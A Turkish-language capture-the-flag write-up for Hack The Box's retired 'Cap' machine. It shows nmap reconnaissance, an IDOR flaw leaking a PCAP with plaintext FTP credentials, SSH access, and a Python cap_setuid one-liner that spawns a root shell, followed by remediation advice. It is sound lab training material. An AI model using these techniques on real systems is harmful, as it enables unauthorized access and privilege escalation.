---

\<div class="writeup-header">
&#x20; \<span class="section-index">HACK THE BOX / RETIRED MACHINE\</span>
&#x20; \<h1>Cap\<span style="color: var(--accent)">.\</span>\</h1>
&#x20; \<p>IDOR · Credential Exposure · Linux Capabilities\</p>
\</div>

\<div class="machine-info">   \<div class="info-item">     \<span>PLATFORM\</span>     \<strong>Hack The Box\</strong>   \</div>   \<div class="info-item">     \<span>OS\</span>     \<strong>Linux\</strong>   \</div>   \<div class="info-item">     \<span>DIFFICULTY\</span>     \<strong class="accent-text">EASY\</strong>   \</div>   \<div class="info-item">     \<span>TARGET IP\</span>     \<strong>10.129.213.109\</strong>   \</div> \</div>

\<div class="writeup-content" markdown="1">

## 01 / Reconnaissance

İlk olarak hedef makine üzerinde açık portları ve çalışan servisleri belirlemek için Nmap taraması gerçekleştirildi.

```bash
nmap -sC -sV -p- --min-rate 5000 -oN nmap.txt 10.129.213.109
```

Tarama sonucunda aşağıdaki portlar tespit edildi:

| Port | Servis | Açıklama               |
| ---- | ------ | ---------------------- |
| 21   | FTP    | File Transfer Protocol |
| 22   | SSH    | Secure Shell           |
| 80   | HTTP   | Web Server             |

Özellikle HTTP servisinin incelenmesi için web uygulamasına geçildi.

## 02 / Web Application Analysis

Tarayıcı üzerinden hedef makinenin 80 numaralı portuna erişildi.

Web uygulamasında ağ trafiği ve sistem bilgileriyle ilgili istatistiklerin görüntülenebildiği bir arayüz bulunuyordu.

Uygulama incelenirken `/data/0` adresi dikkat çekti.

URL içerisindeki sayısal değerin değiştirilmesiyle farklı kayıtların görüntülenebildiği fark edildi.

Bu durum **Insecure Direct Object Reference (IDOR)** zafiyetine işaret ediyordu.

## 03 / IDOR & PCAP Analysis

Uygulamadaki kayıt numarası değiştirilerek farklı ağ trafiği kayıtlarına erişildi.

Örneğin:

```text
http://10.129.213.109/data/0
```

İlgili kayıt üzerinden PCAP dosyası indirildi.

PCAP dosyasını incelemek için Wireshark kullanılabilir.

Ağ trafiği incelendiğinde FTP üzerinden gerçekleştirilen kimlik doğrulama işlemi tespit edildi.

FTP bağlantısında kullanılan bilgiler:

```text
Username: nathan
Password: Buck3tH4TF0RM3!
```

Bu bilgilerle SSH servisi üzerinden bağlantı kurulması denendi.

## 04 / Initial Access

Elde edilen kimlik bilgileri kullanılarak hedef sisteme SSH bağlantısı gerçekleştirildi.

```bash
ssh nathan@10.129.213.109
```

Parola girildikten sonra sisteme `nathan` kullanıcısı olarak erişim sağlandı.

Kullanıcı flag dosyası incelendi:

```bash
cat user.txt
```

## 05 / Privilege Escalation Enumeration

İlk erişimden sonra sistemde root yetkisine ulaşmak için ayrıcalık yükseltme kontrolleri gerçekleştirildi.

Linux sistemlerinde dosyalara atanmış özel yetenekleri (Linux Capabilities) kontrol etmek için aşağıdaki komut kullanıldı:

```bash
getcap -r / 2>/dev/null
```

Çıktıda dikkat çeken satır:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

Burada Python 3.8 çalıştırılabilir dosyasına `cap_setuid` yeteneği atanmıştı.

`cap_setuid`, bir işlemin kullanıcı kimliğini değiştirebilmesine olanak tanır. Bu yetenek yanlış yapılandırıldığında ayrıcalık yükseltme için kullanılabilir.

## 06 / Root Access

Python dosyasının sahip olduğu `cap_setuid` yeteneğinden yararlanılarak kullanıcı kimliği root olarak değiştirildi.

Aşağıdaki komut çalıştırıldı:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Ardından mevcut kullanıcı kontrol edildi:

```bash
id
```

Root erişimi doğrulandıktan sonra root flag dosyasına ulaşıldı:

```bash
cat /root/root.txt
```

Böylece makine tamamlandı.

## 07 / Attack Chain

| Aşama                | Bulgu / Teknik                             |
| -------------------- | ------------------------------------------ |
| Reconnaissance       | Nmap ile açık portların tespiti            |
| Enumeration          | HTTP servisinin incelenmesi                |
| Initial Discovery    | IDOR zafiyeti                              |
| Credential Exposure  | PCAP dosyasında FTP bilgilerinin bulunması |
| Initial Access       | SSH ile `nathan` kullanıcısına erişim      |
| Privilege Escalation | Linux Capabilities / `cap_setuid`          |
| Final Access         | Root shell                                 |

## 08 / Remediation

Bu makinede karşılaşılan güvenlik sorunlarının önüne geçmek için:

- Kullanıcı tarafından erişilebilen kayıtlar sunucu tarafında yetkilendirme kontrollerinden geçirilmelidir.
- Hassas ağ trafiği kayıtları yetkisiz kullanıcıların erişimine açık olmamalıdır.
- FTP yerine şifreli dosya aktarım protokolleri tercih edilmelidir.
- Kimlik bilgileri ağ trafiğinde açık metin olarak gönderilmemelidir.
- Sistem üzerindeki Linux Capabilities düzenli olarak kontrol edilmeli ve gereksiz yetenekler kaldırılmalıdır.

## 09 / Key Takeaways

Bu makinede özellikle üç önemli konu üzerinde pratik kazanıldı:

- **IDOR:** Nesne referanslarının değiştirilmesiyle yetkisiz verilere erişilebilmesi.
- **Credential Exposure:** Ağ trafiğinin incelenmesiyle hassas kimlik bilgilerinin ortaya çıkarılması.
- **Linux Capabilities:** Yanlış yapılandırılmış yeteneklerin ayrıcalık yükseltmeye neden olabilmesi.

Cap makinesi, web uygulaması üzerindeki bir erişim kontrolü probleminin sistem seviyesinde erişime nasıl dönüşebileceğini gösteren güzel bir örnekti.

---

\<a href="{{ '/' | relative_url }}">← Ana Sayfaya Dön\</a>

\</div>
